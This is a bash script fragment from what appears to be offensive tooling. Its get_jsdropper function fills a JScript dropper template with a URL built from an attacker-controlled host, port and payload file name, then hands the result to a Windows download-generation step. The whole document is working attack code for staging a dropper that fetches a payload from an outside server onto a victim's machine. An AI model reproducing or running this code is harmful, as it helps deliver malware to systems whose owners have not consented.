#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_jsdropper() {
    echo "Creating JScript dropper"    
    if [[ -z $target_file ]]; then
        echo "target_file is not set. Please set the target_file variable."
        return 1
    fi
    if [[ ! -f $target_file ]]; then
        echo "target_file does not exist."
        return 1
    fi
    local url=http://$http_ip:$http_port/$target_file
    local dropper_file="jscript_dropper_$target_file.js"
    cp "$SCRIPTDIR/../js/jscript_dropper.js" "jscript_dropper_$target_file.js"
    sed -e "s/{url}/$url/g" -e "s/{filename}/$target_file/g" "$SCRIPTDIR/../js/jscript_dropper.js" > "$dropper_file"
    generate_windows_download "$dropper_file" "$temp_dir/$dropper_file"
}
